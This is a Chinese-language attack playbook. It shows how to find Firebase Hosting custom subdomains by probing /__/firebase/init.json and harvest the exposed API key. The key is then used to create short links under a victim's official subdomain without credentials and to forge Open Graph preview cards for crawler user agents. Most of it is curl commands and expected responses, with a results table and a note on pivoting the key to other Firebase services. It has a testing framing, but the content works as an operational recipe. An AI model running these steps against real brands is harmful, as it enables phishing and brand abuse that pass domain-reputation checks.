# Firebase Dynamic Links「自定义域」变体：在目标自有品牌子域下匿名建短链 + 伪造社交预览卡片

> 与 `firebase-dynamic-links-anon-brand-shortlink-page-link` 的区别：
> 那条针对 **默认域 `<project>.page.link`**（Google 持证的域名）；
> 本条针对 **目标自己绑定的自定义域**（如官方 labs/营销子域）。发现方法、影响面、判据都不同：
> 短链主机名是受害者官方子域，过品牌信任与子域信誉校验；同时 `init.json` 就在该子域上，取证一步到位。

## 适用面
- 目标存在某子域是 **Firebase Hosting 自定义域**（DNS 指向 `*.firebaseapp.com` / `*.web.app` / `*.hosted.app`，或页面出现 Firebase 特征）。
- 该 Firebase 项目启用过 Dynamic Links，并把该子域绑定为 Dynamic Links 短链域。
- 项目 web API key 未限制 HTTP referrer、未启用 App Check（Hosting 自动下发的那把通常如此）。

满足后：任何人无需任何凭据，可在**该官方子域**下创建短链，并完全控制其社交预览标题/描述/图片。

## 前置
- 能直连 Google。**本机挂代理必须 `curl --noproxy '*'`**；Python 用 `requests.Session(); s.trust_env = False`。
- 不需要账号 / Cookie / Token / 验证码 / App Check token / Android 签名头。
- 仅需只读 GET 做侦察；建链请求会留下**不可删除**的短链，测试内容一律用无害占位值。

## Step 0：发现「自定义域型」Dynamic Links（本条新增的侦察动作）
自定义域的 Hosting 站同样暴露保留路径 `/__/firebase/init.json`：
```bash
for d in labs.example.com inv-labs.example.com m.example.com; do
  echo "== $d"
  curl -sS --noproxy '*' -m 10 -w '\n[HTTP %{http_code} | %{size_download}B]\n' \
       "https://$d/__/firebase/init.json"
done
```
命中形态（HTTP 200，约 250–300B）：
```json
{"apiKey":"<REDACTED>","authDomain":"<PROJECT>.firebaseapp.com",
 "databaseURL":"https://<PROJECT>.firebaseio.com",
 "messagingSenderId":"<SENDER_ID>","projectId":"<PROJECT>",
 "storageBucket":"<PROJECT>.appspot.com"}
```
判读：
- JSON 里 `authDomain` 是 `*.firebaseapp.com` 且 `projectId` 自洽 ⇒ 该子域是**同一项目的 Hosting 自定义域**；
- 这个 projectId 往往**不是**主 App 的生产项目（本例是独立的 pre/prod-labs 项目），因此按主域名/APK 提取 key 不一定能覆盖到，必须靠子域枚举撞出来；
- 200 但返回 HTML、或 404 ⇒ 该子域不是 Hosting 自定义域，换候选（可从证书 SAN、历史 DNS、robots/sitemap、CI 泄露的 URL 列表里取）。

## Step 1：确认该自定义域确实是 Dynamic Links 短链域
```bash
KEY='<API_KEY>'
curl -sS --noproxy '*' -X POST \
  "https://firebasedynamiclinks.googleapis.com/v1/shortLinks?key=$KEY" \
  -H 'Content-Type: application/json' \
  -d '{"longDynamicLink":"https://<CUSTOM_DOMAIN>/?link=https%3A%2F%2Fwww.<BRAND>.com%2F",
       "suffix":{"option":"UNGUESSABLE"}}'
```
成功回显：
```json
{"shortLink":"https://<CUSTOM_DOMAIN>/<CODE>",
 "previewLink":"https://<CUSTOM_DOMAIN>/<CODE>?d=1"}
```
> 反向阴性对照：把 `domainUriPrefix` 换成 `https://other.page.link` 会得 400
> `Your project does not own Dynamic Links domain` —— 用来证明域归属。

## Step 2：判「短链真实生效」
```bash
curl -sS -D - -o /dev/null --noproxy '*' "https://<CUSTOM_DOMAIN>/<CODE>"
```
必须看到：`HTTP/2 302` + `location: https://www.<BRAND>.com/`（与自设 link 一致）。

## Step 3：伪造社交预览卡片
在 long link 的 query 追加 `st`（标题）/ `sd`（描述）/ `si`（图片 URL）：
```bash
curl -sS --noproxy '*' -X POST \
  "https://firebasedynamiclinks.googleapis.com/v1/shortLinks?key=$KEY" \
  -H 'Content-Type: application/json' \
  -d '{"longDynamicLink":"https://<CUSTOM_DOMAIN>/?link=https%3A%2F%2Fwww.<BRAND>.com%2F&st=POC-TITLE&sd=POC-DESC&si=https%3A%2F%2Fexample.com%2Fx.png",
       "suffix":{"option":"UNGUESSABLE"}}'
```
爬虫 UA 会被导向**官方子域下**的 `/s` 预览页：
```bash
curl -sS -D - -o /dev/null --noproxy '*' -A 'facebookexternalhit/1.1' \
  "https://<CUSTOM_DOMAIN>/<CODE>"
# HTTP/2 302
# location: https://<CUSTOM_DOMAIN>/s?socialDescription=POC-DESC&socialImageUrl=...&socialTitle=POC-TITLE

curl -sS --noproxy '*' -A 'facebookexternalhit/1.1' \
  "https://<CUSTOM_DOMAIN>/s?socialDescription=POC-DESC&socialImageUrl=https%3A%2F%2Fexample.com%2Fx.png&socialTitle=POC-TITLE"
```
回显应为 200 的 HTML，`<title>`、`og:title`、`og:description`、`og:image`、`twitter:*` 全为提交值。
普通浏览器 UA 不走 `/s`，直接 302 到目标 link；只有 facebookexternalhit / Twitterbot / Googlebot 类 UA 命中预览页。

## Step 4：判据表
| 现象 | 结论 |
|---|---|
| `init.json` 200 + 含 apiKey/projectId | 该子域是 Firebase Hosting 自定义域，key 可零凭据取得 |
| `shortLinks` 200 + shortLink 主机为自有子域 | 品牌子域匿名建链成立 |
| 回读 302 且 Location=自设 link | 短链真实生效 |
| 爬虫 UA → `/s` 页 og:* 回显自设值 | 社交卡片伪造成立 |
| 400 `whitelisted URL patterns` | link 不在项目白名单（本例仅 `www.<BRAND>.com/*`），换白名单内 URL |
| 400 `does not own Dynamic Links domain` | 域不属该 key 所属项目（阴性对照） |
| 400 `Unsupported Suffix option CUSTOM` | suffix 仅 SHORT / UNGUESSABLE |
| 403 / key 受限 | referrer 限制或 App Check 开启，此路不通 → 转同项目其他产品面 |
| 200 但返回 HTML/代理页 | 漏了 `--noproxy '*'` |

## 影响
- 短链主机名 = **受害者自己的官方子域**（不是 Google 的 page.link），可绕过依赖域名/子域信誉的邮件网关与社工判断；
- 标题/描述/图片完全由攻击者控制，且跳转落回真实官网，形成「官方域名 + 官方卡片 + 真站点落地」的投递链；
- 仅构成钓鱼/品牌滥用投递原语：**不提供账号或数据访问**，也**不是任意开放重定向**（白名单只放行主站）。

## 边界与注意
- 短链创建后**无法删除**；测试用 `UNGUESSABLE` 且不投放、不指向敏感地址。
- Dynamic Links 已被 Google 弃用，响应可能带 `warningCode=API_DEPRECATED`，结论需标注时效。
- 同一把 key 通常还能横向探 Firestore / Remote Config / identitytoolkit，按「先取 key，再逐产品面判权」推进。